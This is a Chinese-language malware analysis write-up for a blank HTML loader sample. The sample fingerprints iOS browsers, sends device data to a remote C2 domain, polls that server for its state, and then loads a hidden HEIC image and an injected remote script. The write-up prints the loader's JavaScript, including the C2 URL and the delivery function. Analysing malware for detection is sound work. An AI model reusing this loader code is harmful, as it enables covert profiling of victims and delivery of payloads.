# [sample] 2025-2026 无正文 HTML 参数化远程阶段轮询加载与多模态载荷投递器样本

* **攻击类型**：Web 恶意远程阶段加载器（Remote Stage Loader）· 无可见正文 HTML 结合查询参数设备指纹采集、`XMLHttpRequest` 状态轮询与动态加载远端脚本/畸形图像资源
* **活跃时间与地区**：2025–2026 年捕获（MalwareBazaar 在野样本）· 针对 iOS 移动浏览器（正则提取 `OS (\d+)[._](\d+)` 版本号）进行定向指纹识别与分阶段投递，单样本 HTML 体积 5,290 字节
* **涉事软件与样本**：
  * 外联默认 C2 域名：`https://cdn-api-tokengenerator.us.com`（支持通过 URL 查询参数 `apiBase` 动态覆盖）
  * 上报与控制端点：`/api/track`（设备指纹回传）、`/api/gs_state`（阶段状态轮询）、`/api/pe_ok`（执行状态确认）
  * 本地/同源拉取资源：`evil_43818.heic`（创建不可见 `1×1` `<img>` 及 `fetch` + `createImageBitmap` 解码触发）、`rce_loader.js`（`defer` 动态插入执行的远端脚本）
  * 样本 SHA-256：`15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/BlobSmuggle-TokenGen_15137ac0af55_15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/BlobSmuggle-TokenGen_15137ac0af552c3e.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：无正文空白落地页打开与查询参数初始化

* **行为序列与强迫交互**：
  1. 受害者访问或打开该 5,290 字节的 HTML 页面；文件 `<title></title>` 为空且 `<body>` 内无任何可见表单、按钮或文字元素，页面呈纯空白态，规避基于可见文本关键词或密码框控件的静态检测。
  2. 立即执行的匿名函数通过 `URLSearchParams(location.search)` 读取查询参数 `apiBase`（默认回落至 `https://cdn-api-tokengenerator.us.com`）、`visitor_key`/`vk`、`channelCode`/`channel`/`c` 及 `landing`，构建可变远端控制入口与受害者追踪会话。
* **真实诱骗原话 / 界面文案**：原文与样本实测确认页面 `<title>` 与 `<body>` 均无任何可见文字或诱骗话术。

#### 阶段 2：iOS 版本指纹识别与设备画像上报

* **行为序列与强迫交互**：
  1. 脚本利用正则表达式 `/OS (\d+)[._](\d+)/` 从 `navigator.userAgent` 提取 iOS 系统版本并拼接为 `"IOS <主版本>.<次版本>"`，同时采集 `domain`、`referrer`、`path`、`screen`、`viewport`、`color_depth`、`pixel_ratio`、`connection.effectiveType`、`lang` 与时区 `tz`。
  2. 通过 `fetch(api + "/api/track", {method: "POST", keepalive: true})` 将设备画像与 `X-Visitor-Key` 请求头回传至服务端，完成目标环境筛选。
* **真实诱骗原话 / 界面文案**：本阶段为静默指纹采集与回传动作，无可见界面文案。

#### 阶段 3：指数退避状态轮询与 `pageshow` 持久化保活

* **行为序列与强迫交互**：
  1. 攻击脚本利用 `sessionStorage` 键名（`ds_b9_chain_active`、`ds_b9_chain_start`、`ds_b9_chain_fails`、`ds_pe_cool`）维护冷却期（30 分钟）与最大失败次数（`_maxFails = 2`）。
  2. `_try()` 函数持续通过 `XMLHttpRequest` 轮询 `GET /api/gs_state` 与 `GET /api/pe_ok`：若 `_gs === "2"` 或 `_po === "1"` 则进入 3 天长休眠；若网络出错或状态未就绪，则以初始 3 秒、每次翻倍至上限 60 秒的指数退避间隔重试，并监听 `window.addEventListener("pageshow", ...)` 在页面从浏览器往返缓存恢复（`e.persisted`）时重新触发轮询。
* **真实诱骗原话 / 界面文案**：本阶段为后台异步轮询与状态机控制，无可见界面文案。

#### 阶段 4：满足下发条件后触发 HEIC 图像解码与动态加载远端 JS

* **行为序列与强迫交互**：
  1. 当服务端返回 `_gs === "0"` 且 `_po !== "1"` 时，`_startChain()` 调用 `_runChain()` 执行核心投递链：
  2. 首先创建一个位于视口外（`left:-9999px; top:-9999px; width:1px; height:1px; opacity:0.01`）的 `<img>` 加载 `evil_43818.heic?<时间戳>`，并同时使用 `fetch("evil_43818.heic?t=" + Date.now())` 拉取响应 `blob()` 后送入 `createImageBitmap(b)` 进行图像解码。
  3. 随后通过 `AudioContext` 创建并启动静音循环音频缓冲区（`createBuffer(1, 1, 22050)`，`s.loop = true`）维持页面活动态，每 2 秒更新存活时间戳，并向 `document.body` 动态追加 `<script defer src="rce_loader.js">` 执行远端后续载荷。
* **真实诱骗原话 / 界面文案**：本阶段诱骗或漏洞触发效果取决于未落盘的二阶段 `rce_loader.js` 与 `evil_43818.heic` 载荷，本样本本地字节内未包含任何诱骗 UI 文案。

---

### 真实样本静态逆向与代码对抗特征

* **关键参数解析、轮询状态机与隐蔽资源加载代码**（完整摘自本地样本 `BlobSmuggle-TokenGen_15137ac0af552c3e.html`）：
  * 样本通过空白 DOM 配合 `apiBase` 动态覆盖、iOS UA 提取、`XMLHttpRequest` 状态轮询以及屏外 `evil_43818.heic` + `rce_loader.js` 组合完成无静态诱饵文本的二阶段投递：

```javascript
var qs = function(){ try{ return new URLSearchParams(location.search||"") }catch(e){ return null } }();
var api = (function(){
  try{
    var a = qs && qs.get("apiBase");
    if(a) return String(a).replace(/\/$/, "");
  }catch(e){}
  return "https://cdn-api-tokengenerator.us.com";
})();
var iosVer = (function(){
  try{
    var m = navigator.userAgent.match(/OS (\d+)[._](\d+)/);
    return m ? ("IOS " + m[1] + "." + m[2]) : "";
  }catch(e){ return "" }
})();

function _runChain(){
  try{
    var u = "evil_43818.heic?" + Date.now(), img = new Image();
    img.src = u;
    img.style.cssText = "position:absolute;width:1px;height:1px;opacity:0.01;left:-9999px;top:-9999px;";
    document.body.appendChild(img);
  }catch(e){}
  try{
    fetch("evil_43818.heic?t=" + Date.now())
      .then(function(r){ return r.blob() })
      .then(function(b){ if(typeof createImageBitmap === "function") createImageBitmap(b).then(function(){}).catch(function(){}) })
      .catch(function(){});
  }catch(e){}
  // 启动静音循环 AudioContext 保活并注入 rce_loader.js
  var el = document.createElement("script");
  el.defer = true;
  el.src = "rce_loader.js";
  document.body.appendChild(el);
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本档案基于本地捕获在野恶意样本全文静态逆向撰写）。
* **真实下载样本**：
  * MalwareBazaar 在野样本池捕获实样 | SHA-256：`15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b`
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/BlobSmuggle-TokenGen_15137ac0af55_15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b.zip`
  * 本地样本总库载荷：[BlobSmuggle-TokenGen_15137ac0af552c3e.html](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/BlobSmuggle-TokenGen_15137ac0af552c3e.html)
